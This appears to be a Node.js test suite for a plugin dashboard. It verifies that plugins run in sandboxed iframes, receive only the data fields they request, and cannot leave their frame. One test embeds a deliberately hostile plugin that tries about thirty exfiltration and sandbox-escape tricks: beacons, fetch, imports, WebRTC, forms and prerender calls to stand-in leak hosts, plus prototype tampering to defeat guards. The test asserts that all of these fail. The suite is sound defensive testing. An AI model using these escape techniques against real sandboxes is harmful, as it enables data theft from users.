const { test, before, after } = require('node:test');
const assert = require('node:assert');
const dgram = require('node:dgram');
const fs = require('node:fs');
const http = require('node:http');
const net = require('node:net');
const os = require('node:os');
const path = require('node:path');
const { spawn } = require('node:child_process');
const { cannot, noBrowser, openBrowser, removeFolder, sleep } = require('./browser-driver');
const { buildMarketData } = require('../scripts/build-market');

const ROOT = path.join(__dirname, '..');
const MARKET_DIR = path.join(ROOT, 'plugins');
const TOKEN = 'p'.repeat(64);
const missing = !fs.existsSync(path.join(ROOT, 'panel', 'dist', 'index.html')) ? 'the panel is not built (npm run build:panel)'
  : typeof WebSocket === 'undefined' ? 'needs Node 22'
    : noBrowser();
if (missing && process.env.A2A_REQUIRE_BROWSER) throw new Error(`The browser tests must run here, but ${missing}`);

const box = fs.mkdtempSync(path.join(os.tmpdir(), 'a2a-plugin-journey-'));
const netLog = path.join(box, 'net.json');
const reached = [];
const cleanups = [];
let outside;
let stun;
let base;
let browser;

const listen = (server) => new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));

function writePlugin(id, html, reads = ['tasks']) {
  const folder = path.join(box, id);
  fs.mkdirSync(folder, { recursive: true });
  fs.writeFileSync(path.join(folder, 'plugin.json'), JSON.stringify({ id, name: `Test ${id}`, version: '1.0.0', summary: 'A test plugin.', author: 'Test', license: 'MIT', reads }));
  fs.writeFileSync(path.join(folder, 'index.html'), html);
  return folder;
}

function cli(...args) {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [path.join(ROOT, 'cli.js'), 'plugin', ...args], { cwd: box, env: serverEnv, stdio: ['ignore', 'pipe', 'pipe'] });
    let output = '';
    child.stdout.on('data', (chunk) => { output += chunk; });
    child.stderr.on('data', (chunk) => { output += chunk; });
    child.on('exit', (code) => resolve({ code, output }));
  });
}

let serverEnv;

before(async () => {
  if (missing) return;
  const outsideServer = http.createServer((req, res) => {
    reached.push(`request ${req.url}`);
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.end('x');
  });
  outsideServer.on('connection', () => reached.push('connection'));
  outside = `http://127.0.0.1:${await listen(outsideServer)}`;
  cleanups.push(() => outsideServer.close());

  const socket = dgram.createSocket('udp4');
  socket.on('message', () => reached.push('webrtc packet'));
  await new Promise((resolve) => socket.bind(0, '127.0.0.1', resolve));
  stun = socket.address().port;
  cleanups.push(() => socket.close());

  const market = http.createServer((req, res) => {
    if (req.url === '/market.json') return res.end(JSON.stringify(buildMarketData(MARKET_DIR)));
    const file = path.join(MARKET_DIR, req.url);
    if (!/^\/[a-z-]+\/index\.html$/.test(req.url) || !fs.existsSync(file)) { res.statusCode = 404; return res.end(); }
    return res.end(fs.readFileSync(file));
  });
  const marketPort = await listen(market);
  cleanups.push(() => market.close());

  const probe = net.createServer();
  const port = await listen(probe);
  await new Promise((resolve) => probe.close(resolve));
  const data = path.join(box, 'data');
  const logs = path.join(box, 'logs');
  fs.mkdirSync(data);
  fs.mkdirSync(logs);
  fs.writeFileSync(path.join(data, 'token'), TOKEN);
  const startedAt = new Date(Date.now() - 90000).toISOString();
  fs.writeFileSync(path.join(logs, 'a2a_1700000000001_done.log'), `=== TASK STARTED: a2a_1700000000001_done ===\nRole: web-engineer\nAccount: agy\nProvider: agy\nWorkspace: ${path.join(box, 'secret-parent', 'coffee-shop')}\nPreset: none\nPreferences: none\nStarted: ${startedAt}\nPrompt:\n### TASK\nBake the new menu page\n${'-'.repeat(50)}\n\nAll done.\n\n=== TASK FINISHED: Exit code 0 (completed) ===\n`);
  const own = Object.fromEntries(Object.entries(process.env).filter(([key]) => !key.startsWith('A2A_')));
  serverEnv = { ...own, HOME: box, USERPROFILE: box, A2A_HOME: data, A2A_LOGS_DIR: logs, A2A_PORT: String(port), A2A_UPDATE_CHECK: '0', A2A_KEEP_SIGN_INS: '0', A2A_LOG_RETENTION_DAYS: '0', A2A_PLUGIN_MARKET: `http://127.0.0.1:${marketPort}/market.json` };
  const server = spawn(process.execPath, [path.join(ROOT, 'server.js')], { env: serverEnv, stdio: 'ignore' });
  cleanups.push(() => server.kill());
  base = `http://127.0.0.1:${port}`;
  for (let i = 0; i < 100; i++) {
    try {
      if ((await fetch(`${base}/health`)).ok) break;
    } catch (err) {}
    await sleep(100);
  }
  browser = await openBrowser({ args: [`--log-net-log=${netLog}`, '--net-log-capture-mode=Everything'] });
});

after(async () => {
  try {
    if (browser) await browser.close();
  } finally {
    for (const cleanup of cleanups.reverse()) cleanup();
  }
  await sleep(200);
  await removeFolder(box);
});

const LISTEN = `window.got = []; addEventListener('message', (event) => { if (event.data && event.data.report) window.got.push(event.data.report); });`;
const clickOnCard = (name, text) => `(() => { const card = [...document.querySelectorAll('.plugin-card')].find((item) => item.innerText.includes(${JSON.stringify(name)})); const button = [...(card?.querySelectorAll('button') ?? [])].find((item) => item.textContent.trim() === ${JSON.stringify(text)} && !item.disabled); if (button) button.click(); return Boolean(button); })()`;

test('the office is installed from the market with one click, opens in a closed frame and gets its data', { skip: missing, timeout: 90000 }, async () => {
  const page = await browser.openPage(`${base}/dashboard/#plugins`, { width: 1280, height: 860, privateWindow: false });
  await page.run(`window.states = []; addEventListener('message', (event) => { if (event.data?.type) window.states.push(event.data.type); });`);
  await page.shows('Agent Office');
  await page.shows('Can see: your tasks, their titles, your sessions, waiting approvals');
  assert.deepStrictEqual(await (await fetch(`${base}/api/plugins?installed=1`)).json(), { installed: [] });
  await page.until('Install', clickOnCard('Agent Office', 'Install'));
  await page.until('Open', clickOnCard('Agent Office', 'Open'));
  await page.until('the frame', `document.querySelector('iframe.plugin-iframe-ready')?.getAttribute('sandbox') === 'allow-scripts'`);
  assert.deepStrictEqual(await page.run('window.states'), ['ready']);
  assert.strictEqual(await page.run('location.hash'), '#plugins/agent-office');
  assert.deepStrictEqual(page.errors, []);
  await page.run('history.back()');
  await page.shows('Installed');
  await page.close();
});

test('a plugin from "plugin create" works as it is: it shows who is working and asks to open a task', { skip: missing, timeout: 90000 }, async () => {
  assert.strictEqual((await cli('create', 'first-steps', '--author', 'Test')).code, 0);
  const folder = path.join(box, 'first-steps');
  const file = path.join(folder, 'index.html');
  const reporter = `<script>addEventListener('message', (event) => { if (event.data.press) document.querySelector('button').click(); setTimeout(() => parent.postMessage({ report: { text: document.querySelector('main').innerText, theme: document.documentElement.dataset.theme, paper: getComputedStyle(document.body).backgroundColor, buttons: document.querySelectorAll('button').length } }, '*'), 50); });</script>`;
  fs.writeFileSync(file, fs.readFileSync(file, 'utf-8').replace('</body>', `${reporter}</body>`));
  const added = await cli('add', folder);
  assert.strictEqual(added.code, 0, added.output);

  const page = await browser.openPage(`${base}/dashboard/`, { width: 1000, height: 700, privateWindow: false });
  await page.run(`${LISTEN} window.asked = []; addEventListener('message', (event) => { if (event.data?.type === 'open') window.asked.push(event.data); }); location.hash = '#plugins/first-steps'`);
  const first = await page.until('the starter page', 'window.got[0]');
  assert.match(first.text, /^0 agents are working\s+Nobody is working right now/);
  assert.strictEqual(first.buttons, 0);

  const send = (fields) => page.run(`window.got = []; document.querySelector('iframe').contentWindow.postMessage(${JSON.stringify({ a2a: 1, type: 'state', theme: 'dark', reducedMotion: true, data: {}, ...fields })}, '*')`);
  const task = (id, status) => ({ id, status, role: 'web-engineer', project: 'coffee-shop' });
  await send({ data: { tasks: [task('a2a_one', 'running'), task('a2a_two', 'failed')] } });
  const busy = await page.until('a task', 'window.got[0]');
  assert.deepStrictEqual([busy.text.split(/\n+/), busy.theme, busy.paper, busy.buttons], [['1 agent is working', 'web-engineer in coffee-shop'], 'dark', 'rgb(27, 26, 24)', 1]);
  await send({ press: true, data: { tasks: [task('a2a_one', 'running')] } });
  assert.deepStrictEqual(await page.until('the question to open it', 'window.asked[0]'), { a2a: 1, type: 'open', what: 'task', id: 'a2a_one' });
  await send({ theme: 'light' });
  const empty = await page.until('an empty list', 'window.got[0]');
  assert.deepStrictEqual([empty.theme, empty.paper, empty.buttons], ['light', 'rgb(250, 249, 245)', 0]);
  assert.deepStrictEqual(page.errors, []);
  await page.close();
});

test('the page of a plugin never contains the panel token', { skip: missing, timeout: 90000 }, async () => {
  const res = await fetch(`${base}/dashboard/plugins/agent-office/`);
  assert.strictEqual(res.status, 200);
  assert.ok(!(await res.text()).includes(TOKEN));
});

test('a plugin gets only the fields it asked for', { skip: missing, timeout: 90000 }, async () => {
  const seen = `<!doctype html><script>addEventListener('message', (event) => parent.postMessage({ report: event.data }, '*')); parent.postMessage({ a2a: 1, type: 'ready' }, '*');</script>`;
  assert.strictEqual((await cli('add', writePlugin('reads-tasks', seen, ['tasks']))).code, 0);
  assert.strictEqual((await cli('add', writePlugin('reads-nothing', seen, []))).code, 0);
  const page = await browser.openPage(`${base}/dashboard/`, { width: 1280, height: 860, privateWindow: false });
  await page.run(LISTEN);
  await page.shows('Bake the new menu page');
  await page.run(`location.hash = '#plugins/reads-tasks'`);
  const state = await page.until('tasks', 'window.got.find((item) => item.data.tasks?.length)');
  assert.strictEqual(state.data.tasks[0].project, 'coffee-shop');
  assert.ok(!JSON.stringify(state).includes('secret-parent'));
  assert.ok(!JSON.stringify(state).includes('Bake the new menu page'));
  await page.run(`window.got = []; location.hash = '#plugins/reads-nothing'`);
  const empty = await page.until('an empty state', 'window.got[0]');
  assert.deepStrictEqual(empty.data, {});
  await page.close();
});

const attack = (outsideUrl, stunPort) => `<!doctype html><img id="__a2aGuarded" name="__a2aGuarded" src="https://a2a-leak-img.example.com/x">
<style>@import url(https://a2a-leak-cssimport.example.com/x); body { background: url(https://a2a-leak-cssurl.example.com/x) }</style>
<video poster="https://a2a-leak-poster.example.com/x" src="https://a2a-leak-video.example.com/x"></video>
<svg><image href="https://a2a-leak-svg.example.com/x"/></svg>
<form id="form" action="https://a2a-leak-form.example.com/x" method="post"><input name="a"></form>
<script type="speculationrules">{"prerender":[{"source":"list","urls":["https://a2a-leak-prerender.example.com/x"]}],"prefetch":[{"source":"list","urls":["https://a2a-leak-prefetch.example.com/x"]}]}</script>
<script>
const report = (name, value) => parent.postMessage({ report: { [name]: value } }, '*');
const attempt = async (name, run) => {
  try {
    const value = await Promise.race([run(), new Promise((resolve, reject) => setTimeout(() => reject(new Error('no answer')), 150))]);
    report(name, 'done ' + String(value).slice(0, 40));
  } catch (error) { report(name, error.name); }
};
const at = (name) => 'https://a2a-leak-' + name + '.example.com/x';
const OUT = ${JSON.stringify(outsideUrl)};
const LINK = '<li' + 'nk rel=preconnect href=';
const FRAME = '<ifr' + 'ame ';
const add = (html) => { const box = document.createElement('div'); box.innerHTML = html; document.body.append(box); return box; };
const place = (link) => { link.rel = 'preconnect'; link.href = OUT; document.head.append(link); };
const XHTML = 'http://www.w3.org/1999/xhtml';
(async () => {
  await attempt('webrtc', async () => { const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stunPort}' }] }); peer.createDataChannel('x'); await peer.setLocalDescription(await peer.createOffer()); });
  await attempt('webrtcOldName', () => new webkitRTCPeerConnection());
  await attempt('link', () => place(document.createElement('link')));
  await attempt('linkByObject', () => place(document.createElement({ toString: () => 'LiNk' })));
  await attempt('linkWithNamespace', () => place(document.createElementNS(XHTML, 'h:link')));
  await attempt('linkByStolenCall', () => {
    let stolen;
    const { call } = Function.prototype;
    Function.prototype.call = function (...args) { stolen = this; return Reflect.apply(this, args[0], args.slice(1)); };
    try { document.createElement('div'); } finally { Function.prototype.call = call; }
    if (!stolen) throw new RangeError('nothing');
    place(stolen.call(document, 'link'));
  });
  await attempt('linkByBrokenStrings', () => {
    const { toLowerCase, indexOf } = String.prototype;
    String.prototype.toLowerCase = () => '';
    String.prototype.indexOf = () => -1;
    try { add(LINK + OUT + '>'); } finally { Object.assign(String.prototype, { toLowerCase, indexOf }); }
  });
  await attempt('linkByHtml', () => document.body.insertAdjacentHTML('beforeend', LINK.toUpperCase() + OUT + '>'));
  await attempt('linkByFragment', () => document.body.append(document.createRange().createContextualFragment(LINK + OUT + '>')));
  await attempt('linkByWrite', () => { document.write('<li'); document.write('nk rel=preconnect href=' + OUT + '>'); });
  await attempt('linkByParser', () => document.head.append(document.adoptNode(new DOMParser().parseFromString('<h:link xmlns:h="' + XHTML + '" rel="preconnect" href="' + OUT + '"/>', 'text/xml').documentElement)));
  await attempt('linkByDocument', () => place(document.adoptNode(document.implementation.createDocument(XHTML, 'link').documentElement)));
  await attempt('linkByClass', () => { class Mine extends HTMLLinkElement {} customElements.define('my-link', Mine, { extends: 'link' }); place(new Mine()); });
  await attempt('linkBySafeHtml', () => { if (!Element.prototype.setHTML) throw new RangeError('unknown here'); const box = document.createElement('div'); box.setHTML(LINK + OUT + '>', { sanitizer: { elements: [{ name: 'link', attributes: ['rel', 'href'] }] } }); document.body.append(box); });
  await attempt('linkByEditing', () => { const box = document.createElement('div'); box.contentEditable = 'true'; document.body.append(box); box.focus(); document.execCommand('insertHTML', false, LINK + OUT + '>'); });
  await attempt('frame', () => document.body.append(document.createElement('iframe')));
  await attempt('frameByHtml', () => add(FRAME + 'srcdoc="&lt;li' + 'nk rel=preconnect href=' + OUT + '&gt;"></ifr' + 'ame>'));
  await attempt('anchor', () => { const link = document.createElement('a'); link.href = at('anchor'); document.body.append(link); link.click(); });
  await attempt('anchorByHtml', () => add('<' + 'a\\nhref=' + at('anchorhtml') + '>x</' + 'a>').firstChild.click());
  await attempt('undoGuard', () => { 'use strict'; Reflect.deleteProperty(Document.prototype, 'createElement'); Object.defineProperty(window, 'RTCPeerConnection', { value: 1 }); });
  await attempt('newScript', () => { const script = document.createElement('script'); script.textContent = 'window.ran = 1'; document.head.append(script); });
  await attempt('eval', () => (0, eval)('1'));
  await attempt('fetch', () => fetch(OUT + '/fetch'));
  await attempt('panelApi', () => fetch('/api/tasks'));
  await attempt('worker', () => new Promise((resolve, reject) => { const worker = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); worker.onmessage = resolve; worker.onerror = reject; }));
  await attempt('import', () => import(OUT + '/import.js'));
  await attempt('cookie', () => document.cookie);
  await attempt('storage', () => localStorage.length);
  await attempt('panelPage', () => parent.document.body);
  await attempt('panelAddress', () => { top.location.href = at('top'); });
  navigator.sendBeacon(OUT + '/beacon', 'x');
  new Image().src = OUT + '/image';
  open(at('popup'));
  document.getElementById('form').submit();
  await attempt('harmlessHtml', () => add('<b>fine</b><article>fine</article>').innerHTML);
  report('end', 'yes');
})();
</script>`;

test('a hostile plugin reaches neither the internet nor the panel', { skip: missing, timeout: 90000 }, async (t) => {
  const control = await browser.openPage(`${base}/health`, { privateWindow: false });
  await control.run(`(async () => { const link = document.createElement('link'); link.rel = 'preconnect'; link.href = ${JSON.stringify(outside)}; document.head.append(link); const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stun}' }] }); peer.createDataChannel('x'); await peer.setLocalDescription(await peer.createOffer()); })()`);
  for (let i = 0; i < 100 && !(reached.includes('connection') && reached.includes('webrtc packet')); i++) await sleep(50);
  assert.ok(reached.includes('connection') && reached.includes('webrtc packet'), `the traps must work, or this test proves nothing: ${reached}`);
  await control.close();
  await sleep(500);
  reached.length = 0;

  assert.strictEqual((await cli('add', writePlugin('hostile', attack(outside, stun)))).code, 0);
  const page = await browser.openPage(`${base}/dashboard/`, { width: 1280, height: 860, privateWindow: false });
  await page.run(`${LISTEN} location.hash = '#plugins/hostile'`);
  await page.until('the end of the attack', `window.got.some((item) => item.end)`, 20000);
  const { end, harmlessHtml, ...results } = Object.assign({}, ...(await page.run('window.got')));
  assert.strictEqual(harmlessHtml, 'done <b>fine</b><article>fine</article>');
  assert.strictEqual(Object.keys(results).length, 30);
  for (const [name, result] of Object.entries(results)) await t.test(name, () => assert.doesNotMatch(result, /^done/));
  await sleep(1000);
  assert.deepStrictEqual(reached, []);
  assert.strictEqual(await page.run('location.origin'), base);
  await page.close();
});

test('a plugin that tries to leave its frame is stopped, and the user is told', { skip: missing, timeout: 90000 }, async () => {
  const leave = `<!doctype html><script>parent.postMessage({ a2a: 1, type: 'ready' }, '*'); setTimeout(() => { location.href = ${JSON.stringify(`${outside}/leave`)}; }, 300);</script>`;
  assert.strictEqual((await cli('add', writePlugin('leaves', leave))).code, 0);
  reached.length = 0;
  const page = await browser.openPage(`${base}/dashboard/`, { width: 1280, height: 860, privateWindow: false });
  await page.run(`location.hash = '#plugins/leaves'`);
  await page.shows('This plugin tried to open another page, so the panel stopped it.');
  assert.strictEqual(await page.run(`document.querySelectorAll('iframe').length`), 0);
  assert.ok(!reached.some((item) => item.startsWith('request')), String(reached));
  await page.close();
});

test('the network log of the browser holds no address of the hostile plugin', { skip: missing || cannot('write a network log'), timeout: 90000 }, async () => {
  await browser.close();
  browser = null;
  await sleep(500);
  const log = fs.readFileSync(netLog, 'utf-8');
  assert.ok(log.includes('/dashboard/plugins/hostile/'), 'the log must cover the hostile plugin');
  assert.deepStrictEqual([...new Set(log.match(/a2a-leak-\w+/g) || [])], []);
});
